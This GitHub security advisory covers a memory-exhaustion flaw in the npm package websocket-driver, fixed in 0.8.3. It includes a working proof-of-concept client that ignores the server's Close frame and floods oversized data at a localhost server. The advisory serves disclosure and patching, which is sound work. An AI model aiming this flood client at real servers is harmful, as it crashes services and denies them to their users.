---
id: "ghsa-pgmr-8h6h-x8vv"
title: "GHSA-pgmr-8h6h-x8vv: websocket-driver: Memory exhaustion triggered by client continuing to send message data after the server sent a Close frame"
aliases:
  - "GHSA-pgmr-8h6h-x8vv"
  - "CVE-2026-144302"
order: 79738795
ghsa:
  id: "GHSA-pgmr-8h6h-x8vv"
  severity: "HIGH"
  published: "2026-12-04T21:54:20Z"
  modified: "2026-12-04T21:54:20Z"
  ecosystems:
    - "npm"
  packages:
    - "websocket-driver"
  cwes:
    - "CWE-770"
---

# GHSA-pgmr-8h6h-x8vv: websocket-driver: Memory exhaustion triggered by client continuing to send message data after the server sent a Close frame

| Field | Value |
| --- | --- |
| Advisory | GHSA-pgmr-8h6h-x8vv |
| Aliases | CVE-2026-144302 |
| GitHub severity | HIGH |
| CVSS_V3 | `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:H` |
| Weaknesses | [CWE-770](https://cwe.mitre.org/data/definitions/770.html) |
| Published | 2026-12-04T21:54:20Z |
| Modified | 2026-12-04T21:54:20Z |
| Reviewed by GitHub | 2026-12-04T21:54:20Z |
| Published by NVD | 2026-12-03T18:17:26Z |
| GitHub reviewed | true |
| OSV schema | 1.4.0 |

## Affected packages

Ranges list OSV events: a version is affected from each "introduced" version up to (not including) the next "fixed" version, or through "last_affected".

| Ecosystem | Package | Affected ranges | Last known affected |
| --- | --- | --- | --- |
| npm | websocket-driver | introduced 0, fixed 0.8.3 |  |

## Details

##### Summary

A WebSocket server built using `websocket-driver` can be made to buffer data from the client beyond the limit set by `maxLength`, if it attempts to close the socket but the client ignores this request and continues to send data on a half-open socket.

##### Details

When a `websocket-driver` instance calls `close()`, this has the effect of sending a WebSocket Close frame to the other peer. The peer should respond with its own Close frame and then both parties should close the connection.

If the client ignores the Close frame, and instead continues to send message data, the server will continue to process this data (as it is listening for the client's Close response). However, it does not validate messages as it normally would and fails to reject messages that exceed `maxLength`. This happens even if the server closes the TCP socket, as the client can take advantage of TCP's half-open behaviour to keep sending data.

The client can abuse this to make the server buffer an indefinite volume of data, ignoring the `maxLength` setting, until it runs out of memory and crashes.

This was caused by the driver not enforcing validating on incoming messages. It has been mitigated by making the `close()` method put the parser in a state where `maxLength` will still be enforced, and a too-large message will result in it failing the connection.

##### Proof of concept

Given a server configured as follows, which responds to an incoming message by invoking `driver.close()`:

```js
const net = require('net')
const websocket = require('websocket-driver')

let server = net.createServer((connection) => {
  let driver = websocket.server()

  driver.on('connect', () => {
    if (websocket.isWebSocket(driver)) driver.start()
  })
  driver.on('close', () => connection.end())

  connection.pipe(driver.io).pipe(connection)

  // the application starts the closing handshake, e.g. it rejects a message
  driver.on('message', () => driver.close())
})

server.listen(5077, '127.0.0.1')

// observation only: external memory held by ArrayBuffers (MiB)
setInterval(() => {
  let MiB = Math.round(process.memoryUsage().arrayBuffers / 1048576)
  console.log('ArrayBuffers (MiB): ' + MiB)
}, 1000)
```

A client may connect to this server, send a WebSocket handshake, followed by a simple message, triggering the server's `close()` call. After this, it ignores the server's request to close the socket and instead initiates the sending of a very large message, beyond the size limit normally allowed by the server.

```js
const net = require('net')

let socket = net.connect(5077, '127.0.0.1')

socket.write(
  'GET / HTTP/1.1\r\n' +
  'Host: 127.0.0.1\r\n' +
  'Connection: Upgrade\r\n' +
  'Upgrade: websocket\r\n' +
  `Sec-WebSocket-Key: ${btoa('the sample nonce')}\r\n` +
  'Sec-WebSocket-Version: 13\r\n' +
  '\r\n'
)

socket.once('data', () => {
  // masked text frame, FIN = 1, payload 'a' -> server replies with a Close frame
  socket.write(Buffer.from([0x81, 0x81, 0, 0, 0, 0, 0x61]))

  socket.once('data', () => {
    // ignore the Close frame
    // masked binary frame, FIN = 1, 64-bit payload length = 2^53 - 1
    socket.write(Buffer.from([0x82, 0xff, 0x00, 0x1f, 0xff, 0xff, 0xff, 0xff, 0xff, 0xff, 0, 0, 0, 0]))

    let chunk = Buffer.alloc(1 << 20)
    let flood = () => {
      while (socket.write(chunk)) {}
      socket.once('drain', flood)
    }
    flood()
  })
})

socket.on('error', () => {})
```

When this client connects, the server's memory use will grow indefinitely. After patching, the server rejects the large message and its memory use remains stable.

##### Impact

After a server calls `driver.close()`, an unauthenticated client that ignores the Close frame can make the server buffer unlimited data until it runs out of memory.

## References

- WEB: <https://github.com/faye/websocket-driver-node/security/advisories/GHSA-pgmr-8h6h-x8vv>
- ADVISORY: <https://nvd.nist.gov/vuln/detail/CVE-2026-144302>
- WEB: <https://github.com/faye/websocket-driver-node/commit/7f2a3f45971e302db460b5c9a1bf086dbc1cecf4>
- PACKAGE: <https://github.com/faye/websocket-driver-node>
- WEB: <https://github.com/faye/websocket-driver-node/releases/tag/0.8.3>
